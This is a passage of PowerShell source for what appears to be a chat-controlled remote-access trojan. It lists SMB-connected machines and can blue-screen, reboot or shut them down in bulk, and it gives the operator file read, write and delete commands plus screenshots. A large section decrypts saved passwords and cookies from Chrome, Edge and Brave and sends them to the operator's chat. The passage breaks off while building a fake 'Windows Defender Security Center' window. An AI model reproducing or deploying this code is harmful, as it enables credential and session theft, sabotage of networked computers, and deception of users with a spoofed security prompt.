    try {
        foreach ($n in (Get-NetNeighbor -AddressFamily IPv4 -ErrorAction SilentlyContinue)) {
            if ($n.State -eq 'Unreachable' -or -not $n.LinkLayerAddress) { continue }
            $h = ''
            try { $h = [Net.Dns]::GetHostEntry($n.IPAddress).HostName } catch {}
            if (-not $h) { continue }
            $k = $h.Split('.')[0].ToUpper()
            if (-not $live.ContainsKey($k)) { $live[$k] = '' }
        }
    } catch {}

    foreach ($k in $live.Keys) {
        $rec = $store[$k]
        if (-not $rec) {
            $rec = [pscustomobject]@{ Name=$k; IP=''; MAC=''; User=''; First=(Get-Date).ToString('s'); Last=''; Count=0 }
        }
        if ($live[$k]) { $rec.User = $live[$k] }
        try { $rec.IP = ([Net.Dns]::GetHostAddresses($k) | Where-Object { $_.AddressFamily -eq 'InterNetwork' } | Select-Object -First 1).IPAddressToString } catch {}
        if ($rec.IP) {
            try {
                $nb = Get-NetNeighbor -IPAddress $rec.IP -ErrorAction SilentlyContinue | Select-Object -First 1
                if ($nb -and $nb.LinkLayerAddress) { $rec.MAC = $nb.LinkLayerAddress }
            } catch {}
        }
        $rec.Last  = (Get-Date).ToString('s')
        $rec.Count = [int]$rec.Count + 1
        $store[$k] = $rec
    }
    try {
        $o = @{}
        foreach ($k in $store.Keys) { $o[$k] = $store[$k] }
        $o | ConvertTo-Json -Depth 5 -Compress | Set-Content -LiteralPath $devFile -Force
    } catch {}

    $list = @()
    foreach ($k in $store.Keys) { $list += $store[$k] }
    return ($list | Sort-Object -Property @{Expression={ if ($live.ContainsKey($_.Name)) { 0 } else { 1 } }}, Name)
}

function Format-Devices {
    $d = @(Get-Devices)
    if ($d.Count -eq 0) { return "No devices recorded yet.`nRun /smb on, then wait for clients to connect." }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine('Devices (live SMB sessions first):')
    $i = 1
    foreach ($r in $d) {
        $online = if ($r.Last -and ((Get-Date) - [datetime]$r.Last).TotalMinutes -lt 6) { 'ONLINE' } else { 'seen ' + $r.Last }
        [void]$sb.AppendLine(("{0}. {1}  [{2}]" -f $i, $r.Name, $online))
        if ($r.IP)   { [void]$sb.AppendLine("    ip  : $($r.IP)") }
        if ($r.MAC)  { [void]$sb.AppendLine("    mac : $($r.MAC)") }
        if ($r.User) { [void]$sb.AppendLine("    user: $($r.User)") }
        [void]$sb.AppendLine("    hits: $($r.Count)")
        $i++
    }
    return $sb.ToString()
}

function Get-LiveNames {
    $n = @()
    try { foreach ($s in (Get-SmbSession -ErrorAction Stop)) { if ($s.ClientComputerName) { $n += $s.ClientComputerName } } } catch {}
    if ($n.Count -eq 0) {
        foreach ($r in (Get-Devices)) {
            if ($r.Last -and ((Get-Date) - [datetime]$r.Last).TotalMinutes -lt 10) { $n += $r.Name }
        }
    }
    return ($n | Select-Object -Unique)
}

function Remote-Prep([string]$h) {
    if (-not $script:smb.user) { return }
    try { & net.exe use "\\$h\IPC$" /user:$script:smb.user $script:smb.pass 2>&1 | Out-Null } catch {}
}

function Remote-Reboot([string]$h) {
    Remote-Prep $h
    $o = & shutdown.exe /r /m "\\$h" /f /t 5 2>&1
    return @{ ok = ($LASTEXITCODE -eq 0); out = ($o -join ' ') }
}

function Remote-Shutdown([string]$h) {
    Remote-Prep $h
    $o = & shutdown.exe /s /m "\\$h" /f /t 5 2>&1
    return @{ ok = ($LASTEXITCODE -eq 0); out = ($o -join ' ') }
}

function Get-NotMyFault {
    if ($env:PROCESSOR_ARCHITECTURE -eq 'AMD64') { $exe = Join-Path $dataDir 'NotMyFaultc64.exe' } else { $exe = Join-Path $dataDir 'NotMyFaultc.exe' }
    if (Test-Path -LiteralPath $exe) { return $exe }
    try {
        $zip = Join-Path $dataDir 'nmf.zip'
        Invoke-WebRequest -Uri 'https://download.sysinternals.com/files/NotMyFault.zip' -OutFile $zip -UseBasicParsing -TimeoutSec 90
        Expand-Archive -LiteralPath $zip -DestinationPath $dataDir -Force
        if (Test-Path -LiteralPath $exe) { return $exe }
    } catch { Log "notmyfault dl fail: $($_.Exception.Message)" }
    return $null
}

function Invoke-RemoteBsod([string]$h) {
    $nmf = Get-NotMyFault
    $px  = (Get-Command psexec.exe -ErrorAction SilentlyContinue).Source
    if (-not $px) {
        $cand = Join-Path $dataDir 'PsExec64.exe'
        if (Test-Path -LiteralPath $cand) { $px = $cand }
    }
    if ($px -and $nmf -and (Test-Path -LiteralPath $px)) {
        $a = @("\\$h", '-accepteula', '-nobanner', '-s', '-d')
        if ($script:smb.user) { $a += @('-u', $script:smb.user, '-p', $script:smb.pass) }
        $a += $nmf, 'crash', '0x000000D1'
        $o = & $px @a 2>&1
        if ($LASTEXITCODE -eq 0) { return @{ ok = $true; out = 'BSOD sent' } }
        $r = Remote-Reboot $h
        return @{ ok = $r.ok; out = 'psexec failed, rebooted instead' }
    }
    $r = Remote-Reboot $h
    return @{ ok = $r.ok; out = 'no psexec/NotMyFault, rebooted instead' }
}

function Invoke-LocalBsod {
    $nmf = Get-NotMyFault
    if ($nmf -and (Is-Admin)) {
        & $nmf crash 0x000000D1
        return 'NotMyFault crash triggered'
    }
    if (Is-Admin) {
        foreach ($k in 'HKLM:\SYSTEM\CurrentControlSet\Services\kbdhid\Parameters','HKLM:\SYSTEM\CurrentControlSet\Services\i8042prt\Parameters') {
            try {
                if (-not (Test-Path $k)) { New-Item -Path $k -Force | Out-Null }
                Set-ItemProperty -Path $k -Name CrashOnCtrlScroll -Value 1 -Type DWord -Force
            } catch {}
        }
        Start-Sleep -Milliseconds 400
        try {
            [System.Windows.Forms.SendKeys]::SendWait('^{SCROLLLOCK}')
            Start-Sleep -Milliseconds 400
            [System.Windows.Forms.SendKeys]::SendWait('^{SCROLLLOCK}')
            return 'Ctrl+ScrollLock sent (console must be unlocked; reboot if nothing happens)'
        } catch {}
    }
    & shutdown.exe /r /f /t 5 | Out-Null
    return 'not elevated - forced reboot instead'
}

function Wake([string]$mac) {
    $m = ($mac -replace '[^0-9A-Fa-f]', '')
    if ($m.Length -ne 12) { return $false }
    $b = New-Object byte[] 6
    for ($i = 0; $i -lt 6; $i++) { $b[$i] = [Convert]::ToByte($m.Substring($i * 2, 2), 16) }
    $pkt = $b * 16
    $u = New-Object Net.Sockets.UdpClient
    $u.EnableBroadcast = $true
    [void]$u.Send($pkt, $pkt.Length, (New-Object Net.IPEndPoint([Net.IPAddress]::Broadcast, 9)))
    $u.Close()
    return $true
}

function Shot {
    $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
    $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($b.X, $b.Y, 0, 0, $bmp.Size)
    $p = Join-Path $dataDir ('shot_' + (Get-Date -f 'yyyyMMdd_HHmmss') + '.png')
    $bmp.Save($p, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    return $p
}

# ============================== FILE OPERATIONS ==============================
function Cmd-Read([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /read <path> [start] [count]'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $start = 1
    $count = 200
    if ($t.Count -ge 2) { [void][int]::TryParse($t[1], [ref]$start) }
    if ($t.Count -ge 3) { [void][int]::TryParse($t[2], [ref]$count) }
    if ($start -lt 1) { $start = 1 }
    if ($count -lt 1) { $count = 200 }
    if ($count -gt 800) { $count = 800 }
    $fi = Get-Item -LiteralPath $p
    $raw = Read-Text $p
    $lines = $raw -split "`r?`n"
    $total = $lines.Count
    if ($start -gt $total) { Send $chat "start $start past end (file has $total lines)"; return }
    $last = [Math]::Min($total, $start + $count - 1)
    $body = ($lines[($start - 1)..($last - 1)]) -join "`n"
    $hdr = "$($fi.FullName)`nlines $start-$last of $total, $($fi.Length) bytes"
    Send $chat ($hdr + "`n-----`n" + $body)
    if ($last -lt $total) { Send $chat "/read `"$($fi.FullName)`" $($last + 1) $count for more, or /dl for the whole file" }
}

function Cmd-Tail([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /tail <path> [n]'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $n = 50
    if ($t.Count -ge 2) { [void][int]::TryParse($t[1], [ref]$n) }
    if ($n -lt 1) { $n = 50 }
    if ($n -gt 800) { $n = 800 }
    $lines = (Read-Text $p) -split "`r?`n"
    $total = $lines.Count
    $from = [Math]::Max(1, $total - $n + 1)
    $body = ($lines[($from - 1)..($total - 1)]) -join "`n"
    Send $chat ("$p`nlast $($total - $from + 1) of $total lines`n-----`n" + $body)
}

function Cmd-Write([string]$chat, [string]$arg, [bool]$append) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /write <path> <text>'; return }
    $p = Resolve-Arg $t[0]
    $idx = $arg.IndexOf($t[0])
    $text = ''
    if ($idx -ge 0) { $text = $arg.Substring($idx + $t[0].Length).TrimStart() }
    if ($p -match '^[a-zA-Z][a-zA-Z0-9+.\-]*://') { Send $chat 'path must be local'; return }
    try {
        Write-Text $p $text $append
        $verb = if ($append) { 'appended' } else { 'written' }
        Send $chat "$verb $($text.Length) chars -> $p"
    } catch { Send $chat ("write failed: " + $_.Exception.Message) }
}

function Cmd-Edit([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -lt 3) { Send $chat 'usage: /edit <path> "<old>" "<new>"'; return }
    $p = Resolve-Arg $t[0]
    if (-not $p -or -not (Test-Path -LiteralPath $p -PathType Leaf)) { Send $chat "no file: $p"; return }
    $old = $t[1]
    $new = $t[2]
    try {
        $txt = Read-Text $p
        if (-not $txt.Contains($old)) { Send $chat 'pattern not found'; return }
        $n = ([regex]::Matches($txt, [regex]::Escape($old))).Count
        $txt = $txt.Replace($old, $new)
        [IO.File]::WriteAllText($p, $txt, (New-Object Text.UTF8Encoding $false))
        Send $chat "replaced $n occurrence(s) in $p"
    } catch { Send $chat ("edit failed: " + $_.Exception.Message) }
}

function Cmd-Find([string]$chat, [string]$arg) {
    $t = Tok $arg
    if ($t.Count -eq 0) { Send $chat 'usage: /find <pattern> [path]'; return }
    $pat = $t[0]
    $root = $cwd
    if ($t.Count -ge 2) { $root = Resolve-Arg $t[1] }
    if (-not (Test-Path -LiteralPath $root)) { Send $chat "no path: $root"; return }
    $hits = @()
    try {
        Get-ChildItem -LiteralPath $root -Recurse -File -ErrorAction SilentlyContinue | ForEach-Object {
            if ($hits.Count -ge 60) { return }
            $f = $_
            if ($f.Length -gt 4MB) { return }
            try {
                $c = 0
                foreach ($ln in (Read-Text $f.FullName) -split "`r?`n") {
                    $c++
                    if ($ln -match $pat) {
                        $hits += ("{0}:{1}: {2}" -f $f.FullName, $c, $ln.Trim())
                        if ($hits.Count -ge 60) { break }
                    }
                }
            } catch {}
        }
    } catch {}
    if ($hits.Count -eq 0) { Send $chat "no matches for /$pat/ under $root" ; return }
    Send $chat ("$($hits.Count) match(es)`n-----`n" + ($hits -join "`n"))
}

function Cmd-Stat([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p -or -not (Test-Path -LiteralPath $p)) { Send $chat "no such path: $p"; return }
    $i = Get-Item -LiteralPath $p -Force
    $h = @"
path     : $($i.FullName)
type     : $(if($i.PSIsContainer){'directory'}else{'file'})
size     : $(if($i.PSIsContainer){'-'}else{$i.Length})
created  : $($i.CreationTime)
modified : $($i.LastWriteTime)
accessed : $($i.LastAccessTime)
attrs    : $($i.Attributes)
"@
    if (-not $i.PSIsContainer) {
        try { $h += "sha256   : " + (Get-FileHash -LiteralPath $p -Algorithm SHA256).Hash } catch {}
    }
    Send $chat $h
}

function Cmd-Tree([string]$chat, [string]$arg) {
    $root = if ($arg) { Resolve-Arg ((Tok $arg) | Select-Object -First 1) } else { $cwd }
    if (-not $root -or -not (Test-Path -LiteralPath $root -PathType Container)) { Send $chat "no dir: $root"; return }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine($root)
    $n = 0
    try {
        Get-ChildItem -LiteralPath $root -ErrorAction SilentlyContinue | Sort-Object PSIsContainer -Descending | Select-Object -First 120 | ForEach-Object {
            $n++
            $tag = if ($_.PSIsContainer) { '[D]' } else { '   ' }
            [void]$sb.AppendLine("  $tag $($_.Name)")
            if ($_.PSIsContainer) {
                Get-ChildItem -LiteralPath $_.FullName -ErrorAction SilentlyContinue | Select-Object -First 25 | ForEach-Object {
                    [void]$sb.AppendLine("        $(if($_.PSIsContainer){'[D]'}else{'   '}) $($_.Name)")
                }
            }
        }
    } catch {}
    [void]$sb.AppendLine("($n entries)")
    Send $chat $sb.ToString()
}

function Cmd-Mkdir([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p) { Send $chat 'usage: /mkdir <path>'; return }
    try { New-Item -ItemType Directory -Path $p -Force -ErrorAction Stop | Out-Null; Send $chat "created $p" } catch { Send $chat $_.Exception.Message }
}

function Cmd-Copy([string]$chat, [string]$arg, [bool]$move) {
    $t = Tok $arg
    if ($t.Count -lt 2) { Send $chat 'usage: /cp <src> <dst>'; return }
    $s = Resolve-Arg $t[0]
    $d = Resolve-Arg $t[1]
    if (-not (Test-Path -LiteralPath $s)) { Send $chat "no source: $s"; return }
    try {
        if ($move) { Move-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop }
        else {
            if ((Get-Item -LiteralPath $s).PSIsContainer) { Copy-Item -LiteralPath $s -Destination $d -Recurse -Force -ErrorAction Stop }
            else { Copy-Item -LiteralPath $s -Destination $d -Force -ErrorAction Stop }
        }
        Send $chat "$(if($move){'moved'}else{'copied'}) -> $d"
    } catch { Send $chat $_.Exception.Message }
}

function Cmd-Rm([string]$chat, [string]$arg) {
    $p = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
    if (-not $p) { Send $chat 'usage: /rm <path>'; return }
    if (-not (Test-Path -LiteralPath $p)) { Send $chat "no such path: $p"; return }
    try { Remove-Item -LiteralPath $p -Recurse -Force -ErrorAction Stop; Send $chat "deleted $p" } catch { Send $chat $_.Exception.Message }
}

# ============================== SMB FLEET ACTIONS ==============================
function Fleet-Bsod([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices to hit.'; return }
    Send $chat ('BSOD -> ' + ($n -join ', '))
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Invoke-RemoteBsod $h; [void]$sb.AppendLine("$h : $($r.out)") }
    Send $chat $sb.ToString()
}

function Fleet-Reboot([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Remote-Reboot $h; [void]$sb.AppendLine("$h : $(if($r.ok){'rebooting'}else{$r.out})") }
    Send $chat $sb.ToString()
}

function Fleet-Shutdown([string]$chat) {
    $n = @(Get-LiveNames)
    if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) { $r = Remote-Shutdown $h; [void]$sb.AppendLine("$h : $(if($r.ok){'shutting down'}else{$r.out})") }
    Send $chat $sb.ToString()
}

function Fleet-DestroyTree([string]$chat, [string]$hostFilter, [string]$target) {
    if (-not $target) { Send $chat 'usage: /smb td all <name|pid> | /smb td <host> <name|pid>'; return }
    if ($hostFilter -eq 'all') {
        $n = @(Get-LiveNames)
        if ($n.Count -eq 0) { Send $chat 'No live SMB devices.'; return }
    } else { $n = @($hostFilter) }
    Send $chat ("tree destroy '$target' -> " + ($n -join ', '))
    $sb = New-Object System.Text.StringBuilder
    foreach ($h in $n) {
        $r = Destroy-RemoteTree $h $target
        [void]$sb.AppendLine("$h : $($r.out)")
    }
    Send $chat $sb.ToString()
}

# ============================== CHROME SESSIONS ==============================
$gcmSrc = @'
using System;
using System.Runtime.InteropServices;

public class ChromeGcm {
    [StructLayout(LayoutKind.Sequential)]
    private struct Info {
        public int cbSize; public int dwInfoVersion;
        public IntPtr pbNonce; public int cbNonce;
        public IntPtr pbAuthData; public int cbAuthData;
        public IntPtr pbTag; public int cbTag;
        public IntPtr pbMacContext; public int cbMacContext;
        public int cbAAD; public long cbData; public int dwFlags;
    }
    [DllImport("bcrypt.dll")] private static extern int BCryptOpenAlgorithmProvider(out IntPtr h, string id, string impl, int flags);
    [DllImport("bcrypt.dll")] private static extern int BCryptSetProperty(IntPtr h, string prop, byte[] val, int len, int flags);
    [DllImport("bcrypt.dll")] private static extern int BCryptGenerateSymmetricKey(IntPtr a, out IntPtr k, IntPtr b, int bl, byte[] s, int sl, int f);
    [DllImport("bcrypt.dll")] private static extern int BCryptDecrypt(IntPtr k, byte[] inp, int il, ref Info inf, byte[] iv, int ivl, byte[] o, int ol, out int d, int f);
    [DllImport("bcrypt.dll")] private static extern int BCryptDestroyKey(IntPtr k);
    [DllImport("bcrypt.dll")] private static extern int BCryptCloseAlgorithmProvider(IntPtr h, int f);

    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
        IntPtr alg = IntPtr.Zero, k = IntPtr.Zero, pn = IntPtr.Zero, pt = IntPtr.Zero;
        try {
            if (BCryptOpenAlgorithmProvider(out alg, "AES", null, 8) != 0) return null;
            byte[] mode = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
            if (BCryptSetProperty(alg, "ChainingMode", mode, mode.Length, 0) != 0) return null;
            if (BCryptGenerateSymmetricKey(alg, out k, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;
            pn = Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce, 0, pn, nonce.Length);
            pt = Marshal.AllocHGlobal(tag.Length); Marshal.Copy(tag, 0, pt, tag.Length);
            Info inf = new Info();
            inf.cbSize = Marshal.SizeOf(typeof(Info));
            inf.dwInfoVersion = 1;
            inf.pbNonce = pn; inf.cbNonce = nonce.Length;
            inf.pbTag = pt; inf.cbTag = tag.Length;
            byte[] o = new byte[ct.Length];
            int d = 0;
            if (BCryptDecrypt(k, ct, ct.Length, ref inf, null, 0, o, o.Length, out d, 0) != 0) return null;
            if (d == o.Length) return o;
            byte[] t = new byte[d]; Array.Copy(o, t, d); return t;
        } catch { return null; }
        finally {
            if (pn != IntPtr.Zero) Marshal.FreeHGlobal(pn);
            if (pt != IntPtr.Zero) Marshal.FreeHGlobal(pt);
            if (k != IntPtr.Zero) BCryptDestroyKey(k);
            if (alg != IntPtr.Zero) BCryptCloseAlgorithmProvider(alg, 0);
        }
    }
}
'@

function Read-Varint([byte[]]$b, [ref]$pos) {
    [long]$v = 0
    for ($n = 0; $n -lt 9; $n++) {
        if ($pos.Value -ge $b.Length) { break }
        $c = $b[$pos.Value]
        $pos.Value++
        if ($n -eq 8) { $v = ($v * 256) + $c; break }
        $v = ($v * 128) + ($c -band 0x7F)
        if (($c -band 0x80) -eq 0) { break }
    }
    return [long]$v
}

function Convert-Record([byte[]]$b, [int]$start) {
    $pos = $start
    $hl = [int](Read-Varint $b ([ref]$pos))
    if ($hl -lt 1) { return $null }
    $hdrEnd = $start + $hl
    if ($hdrEnd -gt $b.Length) { return $null }
    $types = New-Object System.Collections.ArrayList
    while ($pos -lt $hdrEnd) { [void]$types.Add([int](Read-Varint $b ([ref]$pos))) }
    $p = $hdrEnd
    $out = New-Object System.Collections.ArrayList
    foreach ($t in $types) {
        if ($t -eq 0) { [void]$out.Add([pscustomobject]@{ Kind='null'; Value=$null }) }
        elseif ($t -ge 1 -and $t -le 6) {
            $sz = @(0,1,2,3,4,6,8)[$t]
            if ($p + $sz -gt $b.Length) { break }
            $p += $sz
            [void]$out.Add([pscustomobject]@{ Kind='int'; Value=$null })
        }
        elseif ($t -eq 7) { if ($p + 8 -gt $b.Length) { break }; $p += 8; [void]$out.Add([pscustomobject]@{ Kind='int'; Value=$null }) }
        elseif ($t -eq 8 -or $t -eq 9) { [void]$out.Add([pscustomobject]@{ Kind='int'; Value=$null }) }
        elseif ($t -ge 12) {
            $sz = [int](($t - 12) / 2)
            if ($p + $sz -gt $b.Length) { break }
            if (($t % 2) -eq 1) {
                [void]$out.Add([pscustomobject]@{ Kind='text'; Value=[Text.Encoding]::UTF8.GetString($b, $p, $sz) })
            } else {
                $arr = New-Object byte[] $sz
                [Array]::Copy($b, $p, $arr, 0, $sz)
                [void]$out.Add([pscustomobject]@{ Kind='blob'; Value=$arr })
            }
            $p += $sz
        }
        else { break }
    }
    return $out
}

function Get-SqliteRecords([string]$path) {
    $res = New-Object System.Collections.ArrayList
    try { $b = [IO.File]::ReadAllBytes($path) } catch { return $res }
    if ($b.Length -lt 128) { return $res }
    $ps = ($b[16] -shl 8) + $b[17]
    if ($ps -eq 1) { $ps = 65536 }
    if ($ps -lt 512) { return $res }
    for ($off = 0; $off -lt $b.Length; $off += $ps) {
        $hdr = 0
        if ($off -eq 0) { $hdr = 100 }
        if ($off + $hdr + 8 -gt $b.Length) { break }
        if ($b[$off + $hdr] -ne 0x0D) { continue }
        $cnt = ($b[$off + $hdr + 3] -shl 8) + $b[$off + $hdr + 4]
        for ($c = 0; $c -lt $cnt; $c++) {
            $pi = $off + $hdr + 8 + 2 * $c
            if ($pi + 1 -ge $b.Length) { break }
            $p = ($b[$pi] -shl 8) + $b[$pi + 1]
            $idx = $off + $p
            if ($idx -ge $b.Length) { continue }
            $i = $idx
            [void](Read-Varint $b ([ref]$i))
            [void](Read-Varint $b ([ref]$i))
            if ($i -ge $b.Length) { continue }
            $rec = Convert-Record $b $i
            if ($rec -and $rec.Count -gt 0) { [void]$res.Add($rec) }
        }
    }
    return $res
}

function Get-ChromeKey([string]$ud) {
    $ls = Join-Path $ud 'Local State'
    if (-not (Test-Path -LiteralPath $ls)) { return $null }
    try {
        $j = Get-Content -LiteralPath $ls -Raw -ErrorAction Stop | ConvertFrom-Json
        $b = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
        if ($b.Length -le 5) { return $null }
        $b = $b[5..($b.Length - 1)]
        return [Security.Cryptography.ProtectedData]::Unprotect($b, $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
    } catch { return $null }
}

function Get-ChromeProfiles {
    $roots = @(
        (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data'),
        (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data'),
        (Join-Path $env:LOCALAPPDATA 'BraveSoftware\Brave-Browser\User Data')
    )
    $out = @()
    foreach ($r in $roots) {
        if (-not (Test-Path -LiteralPath $r)) { continue }
        foreach ($d in (Get-ChildItem -LiteralPath $r -Directory -ErrorAction SilentlyContinue)) {
            if ($d.Name -eq 'Default' -or $d.Name -like 'Profile *') {
                if (Test-Path -LiteralPath (Join-Path $d.FullName 'Login Data')) { $out += $d.FullName }
            }
        }
    }
    return $out
}

function Copy-Locked([string]$src) {
    $t = Join-Path $dataDir ('sq_' + [guid]::NewGuid().ToString('N') + '.db')
    try { Copy-Item -LiteralPath $src -Destination $t -Force -ErrorAction Stop; return $t } catch { return $null }
}

function Decrypt-ChromeBlob([byte[]]$blob, [byte[]]$key) {
    if ($blob.Length -lt 20) { return $null }
    $tag3 = [Text.Encoding]::ASCII.GetString($blob, 0, 3)
    if ($tag3 -eq 'v10') {
        if (-not $key) { return $null }
        try {
            $d = $blob[3..($blob.Length - 1)]
            $aes = [Security.Cryptography.Aes]::Create()
            $aes.Key = $key
            $aes.IV = [Text.Encoding]::ASCII.GetBytes(' ' * 16)
            $aes.Mode = 'CBC'; $aes.Padding = 'PKCS7'
            $dec = $aes.CreateDecryptor()
            $o = $dec.TransformFinalBlock($d, 0, $d.Length)
            $aes.Dispose()
            if ($o.Length -gt 32) { $o = $o[32..($o.Length - 1)] }
            return [Text.Encoding]::UTF8.GetString($o)
        } catch { return $null }
    }
    if ($tag3 -eq 'v20') {
        if (-not $key) { return $null }
        if (-not ('ChromeGcm' -as [type])) { try { Add-Type -TypeDefinition $gcmSrc } catch { return $null } }
        try {
            $nonce = $blob[3..14]
            $tag = $blob[($blob.Length - 16)..($blob.Length - 1)]
            $ct = $blob[15..($blob.Length - 17)]
            $o = [ChromeGcm]::Decrypt($key, $nonce, $ct, $tag)
            if ($o) { return [Text.Encoding]::UTF8.GetString($o) }
        } catch {}
        return $null
    }
    return [Text.Encoding]::UTF8.GetString($blob)
}

function Get-ChromeItems {
    $out = New-Object System.Collections.ArrayList
    foreach ($prof in (Get-ChromeProfiles)) {
        $ud   = Split-Path -Parent $prof
        $leaf = Split-Path -Leaf $prof
        $key  = Get-ChromeKey $ud
        $mail = ''
        try {
            $pr = Get-Content -LiteralPath (Join-Path $prof 'Preferences') -Raw -ErrorAction Stop | ConvertFrom-Json
            if ($pr.account_info) { $mail = [string]$pr.account_info[0].email }
        } catch {}

        $db = Copy-Locked (Join-Path $prof 'Login Data')
        if ($db) {
            foreach ($rec in (Get-SqliteRecords $db)) {
                $oi = -1
                for ($i = 0; $i -lt $rec.Count; $i++) {
                    if ($rec[$i].Kind -eq 'text' -and $rec[$i].Value -match '^https?://') { $oi = $i; break }
                }
                if ($oi -lt 0) { continue }
                $origin = $rec[$oi].Value
                $user = ''
                if ($oi + 1 -lt $rec.Count -and $rec[$oi + 1].Kind -eq 'text') { $user = $rec[$oi + 1].Value }
                $pass = ''
                for ($i = $oi + 1; $i -lt $rec.Count; $i++) {
                    if ($rec[$i].Kind -eq 'blob' -and $rec[$i].Value.Length -gt 4) {
                        $bv = $rec[$i].Value
                        $t3 = [Text.Encoding]::ASCII.GetString($bv, 0, 3)
                        if ($t3 -eq 'v10') {
                            try {
                                $raw = [Security.Cryptography.ProtectedData]::Unprotect($bv[3..($bv.Length - 1)], $null, 'CurrentUser')
                                $pass = [Text.Encoding]::UTF8.GetString($raw)
                            } catch { $pass = '(sealed)' }
                        } elseif ($t3 -eq 'v20') {
                            $x = Decrypt-ChromeBlob $bv $key
                            if ($x) { $pass = $x } else { $pass = '(sealed)' }
                        }
                        break
                    }
                }
                if (-not $user -and -not $pass) { continue }
                $txt = "LOGIN  $origin`n       user: $user`n       pass: $pass"
                [void]$out.Add([pscustomobject]@{ Key = "$leaf|L|$origin|$user|$pass"; Text = $txt })
            }
            Remove-Item -LiteralPath $db -Force -ErrorAction SilentlyContinue
        }

        $db = Copy-Locked (Join-Path $prof 'Cookies')
        if ($db) {
            $n = 0
            foreach ($rec in (Get-SqliteRecords $db)) {
                if ($n -ge 400) { break }
                $hi = -1
                for ($i = 0; $i -lt $rec.Count; $i++) {
                    if ($rec[$i].Kind -eq 'text' -and $rec[$i].Value -match '^\.?[A-Za-z0-9\-]+\.[A-Za-z]{2,}$') { $hi = $i; break }
                }
                if ($hi -lt 0) { continue }
                $hostKey = $rec[$hi].Value
                $cname = ''
                if ($hi + 2 -lt $rec.Count -and $rec[$hi + 2].Kind -eq 'text') { $cname = $rec[$hi + 2].Value }
                $blob = $null
                for ($i = $hi + 1; $i -lt $rec.Count; $i++) {
                    if ($rec[$i].Kind -eq 'blob' -and $rec[$i].Value.Length -gt 20) {
                        $t3 = [Text.Encoding]::ASCII.GetString($rec[$i].Value, 0, 3)
                        if ($t3 -eq 'v10' -or $t3 -eq 'v20') { $blob = $rec[$i].Value; break }
                    }
                }
                if (-not $blob) { continue }
                $val = Decrypt-ChromeBlob $blob $key
                if (-not $val) { continue }
                $txt = "COOKIE $hostKey  $cname=$val"
                [void]$out.Add([pscustomobject]@{ Key = "$leaf|C|$hostKey|$cname|$val"; Text = $txt })
                $n++
            }
            Remove-Item -LiteralPath $db -Force -ErrorAction SilentlyContinue
        }
        if ($mail) { [void]$out.Add([pscustomobject]@{ Key = "$leaf|P"; Text = "PROFILE $leaf  <$mail>" }) }
    }
    return $out
}

function Send-ChromeDump([string]$chat, [bool]$onlyNew) {
    $items = @(Get-ChromeItems)
    if ($items.Count -eq 0) { if (-not $onlyNew) { Send $chat 'no chrome/edge/brave profiles with sessions found' }; return 0 }
    $new = @()
    foreach ($it in $items) {
        if (-not $script:sesSeen.ContainsKey($it.Key)) { $script:sesSeen[$it.Key] = 1; $new += $it }
    }
    if ($new.Count -eq 0) { return 0 }
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.AppendLine("$env:COMPUTERNAME  $(Get-Date -f 'yyyy-MM-dd HH:mm:ss')  +$($new.Count) items")
    foreach ($it in $new) { [void]$sb.AppendLine($it.Text) }
    $txt = $sb.ToString()
    Send $chat $txt
    try { [IO.File]::WriteAllText((Join-Path $dataDir 'sessions.txt'), $txt, (New-Object Text.UTF8Encoding $false)) } catch {}
    return $new.Count
}

function Cmd-Sessions([string]$chat, [string]$arg) {
    $a = $arg.Trim().ToLower()
    if ($a -eq 'stop' -or $a -eq 'off') {
        $script:sesLive = $false
        Send $chat 'session capture stopped'
        return
    }
    if ($a -eq 'once' -or $a -eq 'dump') {
        $script:sesSeen = @{}
        [void](Send-ChromeDump $chat $false)
        return
    }
    if ($a -eq 'clear') { $script:sesSeen = @{}; Send $chat 'cache cleared'; return }
    $script:sesChat = $chat
    $script:sesLive = $true
    $script:sesSeen = @{}
    Send $chat 'capturing browser sessions - /sessions stop to end'
    [void](Send-ChromeDump $chat $false)
}

# ============================== ADMIN GATE ==============================
$gateSrc = @'
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
$ok = $false
$form = New-Object System.Windows.Forms.Form
$form.Text = 'Windows Defender Security Center'
$form.ClientSize = New-Object System.Drawing.Size(566, 418)
